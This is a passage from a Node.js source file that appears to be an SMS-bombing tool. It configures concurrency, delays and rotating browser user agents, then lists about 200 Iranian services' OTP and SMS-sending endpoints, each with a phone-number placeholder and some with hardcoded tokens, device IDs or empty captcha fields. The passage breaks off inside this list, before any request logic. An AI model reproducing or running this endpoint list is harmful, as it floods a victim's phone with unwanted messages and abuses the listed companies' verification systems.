import http from 'node:http';
import { randomUUID } from 'node:crypto';

const PORT = Number(process.env.PORT || 8080);
const DELAY = Number(process.env.DELAY_MS || 800);
const CONCURRENCY = Number(process.env.CONCURRENCY || 6);
const TIMEOUT = Number(process.env.TIMEOUT_MS || 12000);
const MAX_TASKS = 8000;
const JOB_TTL = 1000 * 60 * 30;

const UAS = [
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Linux; Android 14; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Mobile Safari/537.36',
  'Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Mobile/15E148 Safari/604.1',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36 Edg/125.0.0.0',
  'Mozilla/5.0 (X11; Linux x86_64; rv:127.0) Gecko/20100101 Firefox/127.0'
];
const pickUA = () => UAS[Math.floor(Math.random() * UAS.length)];

const s = (id, name, category, method, url, body = null, opts = {}) => ({
  id, name, category, method, url, body,
  captcha: !!opts.captcha,
  form: !!opts.form,
  ctype: opts.ctype || null,
  headers: opts.headers || null,
  timeout: opts.timeout || null
});

const B = (k = 'mobile') => ({ [k]: '{{p0}}' });

const SERVICES = [
  /* ---------- سفر ---------- */
  s('snapp', 'اسنپ', 'سفر', 'POST', 'https://app.snapp.taxi/api/api-passenger-oauth/v2/otp', { cellphone: '{{p98}}' }, { headers: { 'x-app-name': 'passenger-pwa', 'x-app-version': '5.0.0', 'app-version': 'pwa' } }),
  s('snapp2', 'اسنپ (sms/link)', 'سفر', 'POST', 'https://api.snapp.ir/api/v1/sms/link', { phone: '{{p98}}' }),
  s('snapp3', 'اسنپ (ds3)', 'سفر', 'POST', 'https://digitalsignup.snapp.ir/ds3/api/v3/otp?utm_source=snapp.ir&utm_medium=website-button&utm_campaign=menu&cellphone={{p0}}', { cellphone: '{{p0}}' }),
  s('snappdriver', 'اسنپ راننده', 'سفر', 'POST', 'https://digitalsignup.snapp.ir/oauth/drivers/api/v1/otp', { cellphone: '{{p0}}' }),
  s('tapsi', 'تپسی', 'سفر', 'POST', 'https://api.tapsi.cab/api/v2.2/user', { credential: { phoneNumber: '{{p0}}', role: 'PASSENGER' }, otpOption: 'SMS' }),
  s('tapsi2', 'تپسی (v2)', 'سفر', 'POST', 'https://api.tapsi.ir/api/v2.2/user', { credential: { phoneNumber: '{{p0}}', role: 'DRIVER' }, otpOption: 'SMS' }),
  s('tap33', 'تپ۳۳', 'سفر', 'POST', 'https://tap33.me/api/v2/user', { credential: { phoneNumber: '{{p0}}', role: 'BIKER' } }),
  s('jabama', 'جاباما', 'سفر', 'POST', 'https://gw.jabama.com/api/v4/account/send-code', B()),
  s('jabama2', 'جاباما (taraaz)', 'سفر', 'POST', 'https://taraazws.jabama.com/api/v4/account/send-code', B()),
  s('alibaba', 'علی‌بابا', 'سفر', 'POST', 'https://ws.alibaba.ir/api/v3/account/mobile/otp', { phoneNumber: '{{p10}}' }),
  s('alopeyk', 'الوپیک', 'سفر', 'POST', 'https://alopeyk.com/api/sms/send.php', { phone: '{{p0}}' }),
  s('alopeyk2', 'الوپیک (safir)', 'سفر', 'POST', 'https://api.alopeyk.com/safir-service/api/v1/login', { phone: '{{p0}}' }),
  s('snapptrip', 'اسنپ‌تریپ', 'سفر', 'POST', 'https://www.snapptrip.com/register', { lang: 'fa', country_id: '860', password: 'snaptrippass', mobile_phone: '{{p0}}', country_code: '+98', email: 'example@gmail.com' }),
  s('snappbox', 'اسنپ‌باکس', 'سفر', 'POST', 'https://app.snapp-box.com/api/v2/auth/otp/send', { phoneNumber: '{{p0}}' }),
  s('snappexpress', 'اسنپ‌اکسپرس', 'سفر', 'POST', 'https://api.snapp.express/mobile/v4/user/loginMobileWithNoPass?client=PWA&optionalClient=PWA&deviceType=PWA&appVersion=5.6.6&optionalVersion=5.6.6&UDID=bb65d956-f88b-4fec-9911-5f94391edf85', { cellphone: '{{p0}}' }),
  s('snappfood', 'اسنپ‌فود', 'سفر', 'POST', 'https://snappfood.ir/mobile/v2/user/loginMobileWithNoPass?lat=35.774&long=51.418&optionalClient=WEBSITE&client=WEBSITE&deviceType=WEBSITE&appVersion=8.1.0&UDID=39c62f64-3d2d-4954-9033-816098559ae4&locale=fa', { cellphone: '{{p0}}' }),
  s('snappmarket', 'اسنپ‌مارکت', 'سفر', 'POST', 'https://api.snapp.market/mart/v1/user/loginMobileWithNoPass?cellphone={{p0}}'),
  s('safarmoon', 'سفرمون', 'سفر', 'POST', 'https://api1.safaremoon.com/auth/login', { phoneNumber: '{{p0}}' }),
  s('mrbilit', 'ماهان‌بلیت', 'سفر', 'GET', 'https://auth.mrbilit.com/api/login/exists/v2?mobileOrEmail={{p0}}&source=2&sendTokenIfNot=true'),
  s('flightio', 'فلایتیو', 'سفر', 'POST', 'https://flightio.com/bff/Authentication/CheckUserKey', { userKey: '{{p0}}' }),
  s('flightio2', 'فلایتیو (app)', 'سفر', 'POST', 'https://app.flightio.com/bff/Authentication/CheckUserKey', { userKey: '{{p0}}', userKeyType: 1 }),
  s('trip', 'تریپ', 'سفر', 'POST', 'https://gateway.trip.ir/api/registers', { CellPhone: '{{p0}}' }),
  s('trip2', 'تریپ (totp)', 'سفر', 'POST', 'https://gateway.trip.ir/api/Totp', { PhoneNumber: '{{p0}}' }),
  s('shab', 'شب', 'سفر', 'POST', 'https://api.shab.ir/api/fa/sandbox/v_1_4/auth/check-mobile', { mobile: '{{p0}}' }),
  s('otaghak', 'اتاقک', 'سفر', 'POST', 'https://core.otaghak.com/odata/Otaghak/Users/SendVerificationCode', { userName: '{{p0}}' }),
  s('irantic', 'ایرانتیک', 'سفر', 'POST', 'https://www.irantic.com/api/login/request', { mobile: '{{p0}}' }),
  s('ghasedak24', 'قاصدک۲۴', 'سفر', 'POST', 'https://ghasedak24.com/user/ajax_register', { username: '{{p0}}' }),
  s('deniizshop', 'دنیزشاپ', 'سفر', 'POST', 'https://deniizshop.com/api/v1/sessions/login_request', { mobile_phone: '{{p0}}' }),
  s('farvi', 'فاروی', 'سفر', 'POST', 'https://farvi.shop/api/v1/sessions/login_request', { mobile_phone: '{{p0}}' }),
  s('takshop', 'تک‌شاپ', 'سفر', 'POST', 'https://takshopaccessorise.ir/api/v1/sessions/login_request', { mobile_phone: '{{p0}}' }),

  /* ---------- آگهی و املاک ---------- */
  s('sheypoor', 'شیپور', 'آگهی', 'POST', 'https://www.sheypoor.com/api/v10.0.0/auth/send', { username: '{{p0}}' }),
  s('sheypoor2', 'شیپور (auth)', 'آگهی', 'POST', 'https://www.sheypoor.com/auth', { username: '{{p0}}' }),
  s('divar', 'دیوار', 'آگهی', 'POST', 'https://api.divar.ir/v5/auth/authenticate', { phone: '{{p10}}' }),
  s('kilid', 'کیلید', 'املاک', 'POST', 'https://server.kilid.com/global_auth_api/v1.0/authenticate/login/realm/otp/start?realm=PORTAL', B()),
  s('iranamlaak', 'ایران‌املاک', 'املاک', 'POST', 'https://api.iranamlaak.net/authenticate/send/otp/to/mobile/via/sms', { AgencyMobile: '{{p0}}' }),
  s('istgah', 'ایستگاه', 'آگهی', 'POST', 'https://www.istgah.com/api/v1/auth/otp', B()),
  s('mashinbank', 'ماشین‌بانک', 'املاک', 'POST', 'https://mashinbank.com/api2/users/check', { mobileNumber: '{{p0}}' }),

  /* ---------- فروشگاه ---------- */
  s('digikala', 'دیجی‌کالا', 'فروشگاه', 'POST', 'https://api.digikala.com/v1/user/authenticate/', { backUrl: '/', username: '{{p0}}', otp_call: 'false' }),
  s('digikala2', 'دیجی‌کالا (forgot)', 'فروشگاه', 'POST', 'https://api.digikala.com/v1/user/forgot/check/', { username: '{{p0}}' }),
  s('digikalajet', 'دیجی‌کالا جت', 'فروشگاه', 'POST', 'https://api.digikalajet.ir/user/login-register/', { phone: '{{p0}}' }),
  s('basalam', 'باسلام', 'فروشگاه', 'POST', 'https://auth.basalam.com/otp-request', { mobile: '{{p0}}', client_id: 11 }),
  s('basalam2', 'باسلام (graphql)', 'فروشگاه', 'POST', 'https://api.basalam.com/user', { variables: { mobile: '{{p0}}' }, query: 'mutation verificationCodeRequest($mobile: MobileScalar!) { mobileVerificationCodeRequest(mobile: $mobile) { success } }' }),
  s('timcheh', 'تایم‌چی', 'فروشگاه', 'POST', 'https://api.timcheh.com/auth/otp/send', { mobile: '{{p0}}' }),
  s('khanoumi', 'خانومی', 'فروشگاه', 'POST', 'https://www.khanoumi.com/accounts/sendotp', { mobile: '{{p0}}', redirectUrl: '' }),
  s('okala', 'اکالا', 'فروشگاه', 'POST', 'https://api-react.okala.com/C/CustomerAccount/OTPRegister', { mobile: '{{p0}}', deviceTypeCode: 0, confirmTerms: true, notRobot: true }),
  s('mobit', 'موبیت', 'فروشگاه', 'POST', 'https://api.mobit.ir/api/web/v8/register/register', { number: '{{p0}}' }),
  s('banimode', 'بانی‌مد', 'فروشگاه', 'POST', 'https://mobapi.banimode.com/api/v2/auth/request', { phone: '{{p0}}', captcha_token: '' }),
  s('pinket', 'پینکت', 'فروشگاه', 'POST', 'https://pinket.com/api/cu/v2/phone-verification', { phoneNumber: '{{p0}}' }),
  s('torob', 'ترب', 'فروشگاه', 'GET', 'https://api.torob.com/a/phone/send-pin/?phone_number={{p0}}'),
  s('torob2', 'ترب (v4)', 'فروشگاه', 'GET', 'https://api.torob.com/v4/user/phone/send-pin/?phone_number={{p0}}'),
  s('technolife', 'تکنولایف', 'فروشگاه', 'POST', 'https://www.technolife.ir/shop', { query: 'query c($username:String){check_customer_exists(username:$username){result}}', variables: { username: '{{p0}}' }, 'g-recaptcha-response': '' }, { captcha: true }),
  s('digistyle', 'دیجی‌استایل', 'فروشگاه', 'POST', 'https://www.digistyle.com/users/login-register/', { 'loginRegister[email_phone]': '{{p0}}' }, { form: true }),
  s('banankala', 'بانان‌کالا', 'فروشگاه', 'POST', 'https://banankala.com/home/login', { Mobile: '{{p0}}' }),
  s('bahramshop', 'بهرام‌شاپ', 'فروشگاه', 'POST', 'https://api.bahramshop.ir/api/user/validate/username', { username: '{{p0}}' }),
  s('a4baz', 'آ۴باز', 'فروشگاه', 'POST', 'https://a4baz.com/api/web/login', { cellphone: '{{p0}}' }),
  s('rojashop', 'روژا‌شاپ', 'فروشگاه', 'POST', 'https://rojashop.com/api/auth/sendOtp', { mobile: '{{p0}}' }, { form: true }),
  s('rojashop2', 'روژا‌شاپ (register)', 'فروشگاه', 'POST', 'https://rojashop.com/api/send-otp-register', { mobile: '{{p0}}' }),
  s('melix', 'ملیکس', 'فروشگاه', 'POST', 'https://melix.shop/site/api/v1/user/otp', { mobile: '{{p0}}' }),
  s('safiran', 'سافیران', 'فروشگاه', 'POST', 'https://safiran.shop/login', { mobile: '{{p0}}' }),
  s('hyperjan', 'هایپرژان', 'فروشگاه', 'POST', 'https://shop.hyperjan.ir/api/users/manage', { mobile: '{{p0}}' }),
  s('dicardo', 'دیکاردو', 'فروشگاه', 'POST', 'https://dicardo.com/main/sendsms', { phone: '{{p0}}' }),
  s('tikban', 'تیک‌بان', 'فروشگاه', 'POST', 'https://tikban.com/Account/LoginAndRegister', { CellPhone: '{{p0}}' }),
  s('tnovin', 'تی‌نوین', 'فروشگاه', 'POST', 'http://shop.tnovin.com/login', { phone: '{{p0}}' }),
  s('offdecor', 'آف‌دکور', 'فروشگاه', 'POST', 'https://www.offdecor.com/index.php?route=account/login/sendCode', { phone: '{{p0}}' }),
  s('exo', 'اکسو', 'فروشگاه', 'POST', 'https://exo.ir/index.php?route=account/mobile_login', { mobile_number: '{{p0}}' }),
  s('shahrfarsh', 'شهر‌فرش', 'فروشگاه', 'POST', 'https://shahrfarsh.com/Account/Login', { phoneNumber: '{{p0}}' }, { form: true }),
  s('takfarsh', 'تک‌فرش', 'فروشگاه', 'POST', 'https://takfarsh.com/wp-content/themes/bakala/template-parts/send.php', { phone_email: '{{p0}}' }),
  s('beheshticarpet', 'بهشتی‌کارپت', 'فروشگاه', 'POST', 'https://shop.beheshticarpet.com/my-account/', { billing_mobile: '{{p0}}' }),
  s('kafegheymat', 'کافه‌قیمت', 'فروشگاه', 'POST', 'https://kafegheymat.com/shop/getLoginSms', { phone: '{{p0}}' }),
  s('mobogift', 'مبوگیفت', 'فروشگاه', 'POST', 'https://mobogift.com/signin', { username: '{{p0}}' }),
  s('tamland', 'تم‌لند', 'فروشگاه', 'POST', 'https://1401api.tamland.ir/api/user/signup', { Mobile: '{{p0}}' }),
  s('opco', 'اوپکو', 'فروشگاه', 'POST', 'https://shop.opco.co.ir/index.php?route=extension/module/login_verify/update_register_code', { telephone: '{{p0}}' }),
  s('hamlex', 'هملکس', 'فروشگاه', 'POST', 'https://hamlex.ir/register.php', { phoneNumber: '{{p0}}' }, { form: true }),
  s('dastkhat', 'دست‌خط', 'فروشگاه', 'POST', 'https://dastkhat-isad.ir/api/v1/user/store', { mobile: '{{p0}}', countryCode: 98, device_os: 2 }),
  s('irwco', 'ایران‌وکو', 'فروشگاه', 'POST', 'https://irwco.ir/register', { mobile: '{{p0}}' }),
  s('kalaoye', 'کالای', 'فروشگاه', 'POST', 'https://kalaoye.com/api/v1/auth/otp', B()),
  s('bornosmode', 'برنوس‌مد', 'فروشگاه', 'POST', 'https://bornosmode.ir/api/otp', B()),
  s('livito', 'لیویت', 'فروشگاه', 'POST', 'https://livito.ir/api/auth/send-code', { phone: '{{p0}}' }),
  s('b2n', 'بی‌تو‌ان', 'فروشگاه', 'POST', 'https://b2n.ir/api/otp', B()),
  s('baarbaanet', 'باربانت', 'فروشگاه', 'POST', 'https://baarbaanet.com/api/send-otp', { phone: '{{p0}}' }),
  s('komodaa', 'کومودا', 'فروشگاه', 'POST', 'https://komodaa.com/api/v1/auth/otp', B()),
  s('allinco', 'آلینکو', 'فروشگاه', 'POST', 'https://api.allinco.ir/auth/send-otp', { phone: '{{p0}}' }),
  s('pubisha', 'پوبیشا', 'فروشگاه', 'POST', 'https://www.pubisha.com/login/checkCustomerActivation', { mobile: '{{p0}}' }, { form: true }),
  s('sahapps', 'سحاپ', 'فروشگاه', 'POST', 'https://sahabapps.com/SahabSite_Controller/Verify_MobileNumber_Register_c/', { mobile: '{{p0}}' }, { form: true }),
  s('tagmond', 'تگ‌ماند', 'فروشگاه', 'POST', 'https://tagmond.com/phone_number', { utf8: '✓', phone_number: '{{p0}}', 'g-recaptcha-response': '' }, { form: true }),
  s('glite', 'گلایت', 'فروشگاه', 'POST', 'https://www.glite.ir/wp-admin/admin-ajax.php', { action: 'logini_first', login: '{{p0}}' }, { form: true }),
  s('refahtea', 'رفاه‌چای', 'فروشگاه', 'POST', 'https://refahtea.ir/wp-admin/admin-ajax.php', { mobile: '{{p0}}' }, { form: true }),
  s('sabziman', 'سبزی‌من', 'فروشگاه', 'POST', 'https://sabziman.com/wp-admin/admin-ajax.php', { action: 'newphoneexist', phonenumber: '{{p0}}' }, { form: true }),
  s('novinbook', 'نوین‌بوک', 'فروشگاه', 'POST', 'https://novinbook.com/index.php?route=account/phone', { phone: '{{p0}}' }),
  s('olgoobooks', 'الگو‌بوک', 'فروشگاه', 'POST', 'https://www.olgoobooks.ir/sn/userRegistration/?&requestedByAjax=1&elementsId=userRegisterationBox', { 'contactInfo[mobile]': '{{p0}}', 'contactInfo[agreementAccepted]': '1', 'contactInfo[teachingFieldId]': '1', 'contactInfo[eduGradeIds][7]': '7', submit_register: '1' }),

  /* ---------- رمزارز ---------- */
  s('abantether', 'آبان‌تتر', 'رمزارز', 'POST', 'https://abantether.com/users/register/phone/send/', { phoneNumber: '{{p0}}' }),
  s('bit24', 'بیت۲۴', 'رمزارز', 'POST', 'https://bit24.cash/auth/bit24/api/v3/auth/check-mobile', { mobile: '{{p0}}' }),
  s('bit24b', 'بیت۲۴ (app)', 'رمزارز', 'POST', 'https://bit24.cash/app/api/auth/check-mobile', { mobile: '{{p0}}' }),
  s('bitpin', 'بیت‌پین', 'رمزارز', 'POST', 'https://api.bitpin.org/v2/usr/signin/', { phone: '{{p0}}' }),
  s('bitpin2', 'بیت‌پین (sub)', 'رمزارز', 'POST', 'https://api.bitpin.ir/v1/usr/sub_phone/', { phone: '{{p0}}' }),
  s('bitbarg', 'بیت‌برگ', 'رمزارز', 'POST', 'https://api.bitbarg.com/api/v1/authentication/registerOrLogin', { phone: '{{p0}}' }),
  s('bitex24', 'بیتکس۲۴', 'رمزارز', 'POST', 'https://bitex24.com/api/v1/auth/sendSms?mobile={{p0}}&dial_code=0'),
  s('raybit', 'ریبیت', 'رمزارز', 'POST', 'https://api.raybit.net:3111/api/v1/authentication/register/mobile', { mobile: '{{p0}}', side: 'web' }),
  s('chartex', 'چارتنکس', 'رمزارز', 'POST', 'https://api.chartex.net/api/v2/user/validate', { mobile: '{{p0}}', country_code: 'IR', provider_code: 'RUBIKA' }),
  s('iranicard', 'ایرانی‌کارت', 'رمزارز', 'POST', 'https://api.iranicard.ir/api/v1/register', { mobile: '{{p0}}' }),
  s('3tex', 'تری‌تکس', 'رمزارز', 'POST', 'https://3tex.io/api/1/users/validation/mobile', { receptorPhone: '{{p0}}' }),
  s('zarinplus', 'زرین‌پلاس', 'رمزارز', 'POST', 'https://api.zarinplus.com/user/zarinpal-login', { phone_number: '{{p98n}}' }),
  s('zarinplus2', 'زرین‌پلاس (otp)', 'رمزارز', 'POST', 'https://zarinplus.com/api/send-otp', { phone: '{{p0}}' }),

  /* ---------- مالی و بیمه ---------- */
  s('bama', 'بیمه باما', 'بیمه', 'POST', 'https://bama.ir/signin-checkforcellnumber', { cellNumber: '{{p0}}' }, { form: true }),
  s('bama2', 'بیمه باما (otp)', 'بیمه', 'POST', 'https://account.bama.ir/api/otp/generate/v2', { CellNumber: '{{p0}}', Appname: 'bamawebapplication', smsfor: 6 }),
  s('lendo', 'لندو', 'مالی', 'POST', 'https://api.lendo.ir/api/customer/auth/send-otp', { mobile: '{{p0}}' }),
  s('vandar', 'وندار', 'مالی', 'POST', 'https://api.vandar.io/account/v1/check/mobile', { mobile: '{{p0}}' }),
  s('azki', 'ازکی', 'بیمه', 'POST', 'https://www.azki.com/api/v1/auth/send-otp', { mobile: '{{p0}}' }),
  s('mydigipay', 'دیجی‌پی', 'مالی', 'POST', 'https://app.mydigipay.com/digipay/api/users/send-sms', { cellNumber: '{{p0}}', device: { deviceId: 'a16e6255-17c3-431b-b047-3f66d24c286f', deviceModel: 'WEB_BROWSER', deviceAPI: 'WEB_BROWSER', osName: 'WEB' } }),
  s('sibbank', 'سیب‌بانک', 'مالی', 'POST', 'https://api.sibbank.ir/v1/auth/login', { phone_number: '{{p0}}' }),
  s('pooleno', 'پولنو', 'مالی', 'POST', 'https://api.pooleno.ir/v1/auth/check-mobile', { mobile: '{{p0}}' }),
  s('dadhesab', 'دادحساب', 'مالی', 'POST', 'https://api.dadhesab.ir/user/entry', { username: '{{p0}}' }),
  s('paymishe', 'پی‌میشه', 'مالی', 'POST', 'https://api.paymishe.com/api/v1/otp/registerOrLogin', { mobile: '{{p0}}' }),
  s('alinance', 'آلیننس', 'مالی', 'POST', 'https://api.alinance.com/user/register/mobile/send/', { phone_number: '{{p0}}' }),
  s('arshiyan', 'ارشیان', 'مالی', 'POST', 'https://api.arshiyan.com/send_code', { country_code: '98', phone_number: '{{p10}}' }),
  s('ehteraman', 'اعتبار‌مان', 'مالی', 'POST', 'https://api.ehteraman.com/api/request/otp', { mobile: '{{p0}}' }),
  s('rayshomar', 'رای‌شمار', 'مالی', 'POST', 'https://api.rayshomar.ir/api/Register/RegistrMobile', { MobileNumber: '{{p0}}' }),
  s('hbbs', 'همراه‌بانک', 'مالی', 'POST', 'https://api.hbbs.ir/authentication/SendCode', { MobileNumber: '{{p0}}' }),
  s('mci', 'همراه اول', 'مالی', 'POST', 'https://api-ebcom.mci.ir/services/auth/v1.0/otp', { msisdn: '{{p0}}' }),

  /* ---------- رسانه ---------- */
  s('namava', 'نماوا', 'رسانه', 'POST', 'https://www.namava.ir/api/v1.0/accounts/registrations/by-phone/request', { UserName: '{{p98}}' }),
  s('filmnet', 'فیلم‌نت', 'رسانه', 'POST', 'https://api-v2.filmnet.ir/access-token/users/{{p0}}/otp'),
  s('taaghche', 'طاقچه', 'رسانه', 'POST', 'https://gw.taaghche.com/v4/site/auth/signup', { contact: '{{p0}}' }),
  s('sibche', 'سیبچه', 'رسانه', 'POST', 'https://api.sibche.com/profile/sendCode', { mobile: '{{p0}}' }),
  s('gapfilm', 'گپ‌فیلم', 'رسانه', 'POST', 'https://core.gapfilm.ir/api/v3.1/Account/Login', { Type: '3', Username: '{{p10}}' }),
  s('cinematicket', 'سینما‌تیکت', 'رسانه', 'POST', 'https://cinematicket.org/api/v1/users/signup', { phone_number: '{{p0}}' }),
  s('watchonline', 'واچ‌آنلاین', 'رسانه', 'POST', 'https://api.watchonline.shop/api/v1/otp/request', { mobile: '{{p0}}' }),
  s('virgool', 'ویرگول', 'رسانه', 'POST', 'https://virgool.io/api/v1.4/auth/verify', { method: 'phone', identifier: '{{p0}}' }),
  s('tajtehran', 'تاج‌تهران', 'رسانه', 'POST', 'https://tajtehran.com/RegisterRequest', { mobile: '{{p0}}', password: 'mamad1234' }, { form: true }),
  s('kcd', 'کی‌سی‌دی', 'رسانه', 'POST', 'https://api.kcd.app/api/v1/auth/login', { mobile: '{{p0}}' }),

  /* ---------- کتاب ---------- */
  s('iranketab', 'ایران‌کتاب', 'کتاب', 'POST', 'https://www.iranketab.ir/account/register', { UserName: '{{p0}}' }),
  s('ketabchi', 'کتاب‌چی', 'کتاب', 'POST', 'https://ketabchi.com/api/v1/auth/requestVerificationCode', { phoneNumber: '{{p0}}' }),
  s('hiword', 'های‌ورد', 'کتاب', 'POST', 'https://hiword.ir/wp-json/otp-login/v1/login', { identifier: '{{p0}}' }),

  /* ---------- پیام‌رسان ---------- */
  s('gap', 'گپ', 'پیام‌رسان', 'GET', 'https://core.gap.im/v1/user/add.json?mobile=%2B{{p98n}}', null, { headers: { 'x-version': '4.5.7', appversion: 'web' } }),
  s('rubika', 'روبیکا', 'پیام‌رسان', 'POST', 'https://messengerg2c4.iranlms.ir/', { api_version: '3', method: 'sendCode', data: { phone_number: '{{p98n}}', send_type: 'SMS' } }, { ctype: 'text/plain' }),
  s('shad', 'شاد', 'پیام‌رسان', 'POST', 'https://shadmessenger12.iranlms.ir/', { api_version: '3', method: 'sendCode', data: { phone_number: '{{p98n}}', send_type: 'SMS' } }, { ctype: 'text/plain' }),
  s('eitaa', 'ایتا', 'پیام‌رسان', 'POST', 'https://eitaa.com/api/auth/send-code', { phone: '{{p98}}' }),
  s('bale', 'بله', 'پیام‌رسان', 'POST', 'https://ble.ir/api/v1/auth/send-code', { phone: '{{p98}}' }),

  /* ---------- آموزش ---------- */
  s('classino', 'کلاسینو', 'آموزش', 'POST', 'https://student.classino.com/otp/v1/api/login', { mobile: '{{p0}}' }),
  s('classino2', 'کلاسینو (nx)', 'آموزش', 'POST', 'https://nx.classino.com/otp/v1/api/login', { mobile: '{{p0}}' }),
  s('mihanpezeshk', 'میهن‌پزشک', 'آموزش', 'POST', 'https://www.mihanpezeshk.com/ConfirmCodeSbm_Patient', { _token: 'bBSxMx7ifcypKJuE8qQEhahIKpcVApWdfZXFkL8R', mobile: '{{p0}}', recaptcha: '' }, { form: true }),
  s('kodakamoz', 'کودک‌آموز', 'آموزش', 'POST', 'https://www.kodakamoz.com/wp-admin/admin-ajax.php', { action: 'digits_check_mob', countrycode: '+98', mobileNo: '{{p0}}', login: '2', digits: '1', json: '1' }, { form: true }),

  /* ---------- سلامت ---------- */
  s('doctoreto', 'دکترتو', 'سلامت', 'POST', 'https://api.doctoreto.com/api/web/patient/v1/accounts/register', { country_id: 205, mobile: '{{p10}}' }),
  s('drnext', 'دکتر نکست', 'سلامت', 'POST', 'https://cyclops.drnext.ir/v1/patients/auth/send-verification-token', { source: 'besina', mobile: '{{p0}}' }),
  s('nobat', 'نوبت', 'سلامت', 'POST', 'https://nobat.ir/api/public/patient/login/phone', { mobile: '{{p10}}' }),
  s('tebinja', 'تبینجا', 'سلامت', 'POST', 'https://www.tebinja.com/api/v1/users', { username: '{{p0}}' }),
  s('pezeshket', 'پزشک‌نت', 'سلامت', 'POST', 'https://api.pezeshket.com/core/v1/auth/requestCode', { mobileNumber: '{{p0}}' }),
  s('mamifood', 'مامی‌فود', 'سلامت', 'POST', 'https://mamifood.org/Registration.aspx/SendValidationCode', { Phone: '{{p0}}' }),

  /* ---------- خودرو ---------- */
  s('hamrahmech', 'همراه مکانیک', 'خودرو', 'POST', 'https://www.hamrah-mechanic.com/api/v1/membership/otp', { PhoneNumber: '{{p0}}', prevDomainUrl: 'https://www.google.com/' }),
  s('miare', 'میاره', 'خودرو', 'POST', 'https://www.miare.ir/api/otp/driver/request/', { phone_number: '{{p0}}' }),
  s('khodro45', 'خودرو۴۵', 'خودرو', 'POST', 'https://khodro45.com/api/v1/customers/otp/', { mobile: '{{p0}}' }),
  s('bikoplus', 'بایکو‌پلاس', 'خودرو', 'POST', 'https://bikoplus.com/account/check-phone-number', { phoneNumber: '{{p0}}' }),
  s('mootanroo', 'موتورو', 'خودرو', 'POST', 'https://api.mootanroo.com/api/v3/auth/send-otp', { PhoneNumber: '{{p0}}' }),
  s('okcs', 'اوکی‌سی‌اس', 'خودرو', 'POST', 'https://my.okcs.com/api/check-mobile', { mobile: '{{p0}}' }),

  /* ---------- خدمات ---------- */
  s('ostadkr', 'استادکار', 'خدمات', 'POST', 'https://api.ostadkr.com/login', { mobile: '{{p0}}' }),
  s('buskool', 'باسکول', 'خدمات', 'POST', 'https://www.buskool.com/send_verification_code', { phone: '{{p0}}' }),
  s('chamedoon', 'چمدون', 'خدمات', 'POST', 'https://chamedoon.com/api/v1/membership/guest/request_mobile_verification', { mobile: '{{p0}}', origin: '/', referrer_id: '' }),
  s('achareh', 'آچاره', 'خدمات', 'POST', 'https://api.achareh.co/v2/accounts/login/', { phone: '{{p98n}}' }),
  s('zigap', 'زی‌گپ', 'خدمات', 'POST', 'https://zigap.smilinno-dev.com/api/v1.6/authenticate/sendotp', { phoneNumber: '{{p98}}' }),
  s('itoll', 'آی‌تول', 'خدمات', 'POST', 'https://app.itoll.com/api/v1/auth/login', { mobile: '{{p0}}' }),
  s('dosma', 'دسما', 'خدمات', 'POST', 'https://app.dosma.ir/api/v1/account/send-otp/', { mobile: '{{p0}}' }),
  s('dosma2', 'دسما (verify)', 'خدمات', 'POST', 'https://app.dosma.ir/sendverify/', { username: '{{p0}}' }),
  s('anargift', 'انارگیفت', 'خدمات', 'POST', 'https://api.anargift.com/api/v1/auth/auth', { mobile_number: '{{p0}}' }),
  s('paklean', 'پاک‌لین', 'خدمات', 'POST', 'https://client.api.paklean.com/user/resendCode', { username: '{{p0}}' }),
  s('paklean2', 'پاک‌لین (download)', 'خدمات', 'POST', 'https://client.api.paklean.com/download', { tel: '{{p0}}' }),
  s('topnoor', 'تاپ‌نور', 'خدمات', 'POST', 'https://backend.topnoor.ir/web/v1/user/otp', { mobile: '{{p0}}' }),
  s('garcon', 'گارسون', 'خدمات', 'POST', 'https://garcon.tandori.ir/users/v1/main/login', { phone: '{{p0}}' }),
  s('uphone', 'یو‌فون', 'خدمات', 'POST', 'https://server.uphone.ir/api/v1/login/otp/request', { mobile: '{{p0}}' }),
  s('sibirani', 'سیب‌ایرانی', 'خدمات', 'POST', 'https://sandbox.sibirani.ir/api/v1/user/invite', { username: '{{p0}}' }),
  s('sibbazar', 'سیب‌بازار', 'خدمات', 'POST', 'https://sandbox.sibbazar.com/api/v1/user/invite', { username: '{{p0}}' }),
  s('offch', 'آفچ', 'خدمات', 'POST', 'https://api.offch.com/auth/otp', { username: '{{p0}}' }),
  s('rokla', 'روکلا', 'خدمات', 'POST', 'https://api.rokla.ir/api/request/otp', { mobile: '{{p0}}' }),
  s('moshaveran724', 'مشاوران۷۲۴', 'خدمات', 'POST', 'https://moshaveran724.ir/m/pms.php', { againkey: '{{p0}}', cache: 'false' }, { form: true }),
  s('balad', 'بلد', 'خدمات', 'POST', 'https://account.api.balad.ir/api/web/auth/login/', { phone_number: '{{p0}}', os_type: 'W' }),
  s('homtick', 'همتیک', 'خدمات', 'POST', 'https://auth.homtick.com/api/V1/User/GetVerifyCode', { mobileOrEmail: '{{p0}}', deviceCode: 'd520c7a8-421b-4563-b955-f5abc56b97ec', firstName: '', lastName: '', password: '' }),
  s('kardoon', 'کاردون', 'خدمات', 'POST', 'https://app.kardoon.ir:4433/api/users', { optype: 15, userid: 0, mobile: '{{p0}}', firstname: '', lastname: '', cityid: 0, email: '', birthdate: '', gender: 'False', avatarid: 0, packagename: '', versioncode: -1, tokenkey: '', username: '', password: '', connectionname: 'MainConStr' }),
  s('amoomilad', 'عمو میلاد', 'خدمات', 'POST', 'https://amoomilad.demo-hoonammaharat.ir/api/v1.0/Account/Sendcode', { Token: '5c486f96df46520d1e4d4a998515b1de02392c9b903a7734ec2798ec55be6e5c', DeviceId: 1, PhoneNumber: '{{p0}}', Helper: 77942 }),
  s('raghamapp', 'رقم‌اپ', 'خدمات', 'POST', 'https://web.raghamapp.com/api/users/code', { phone: '{{p0}}' }),
  s('mazoocandle', 'مازو‌کندل', 'خدمات', 'POST', 'https://mazoocandle.ir/login', { phone: '{{p0}}' }),
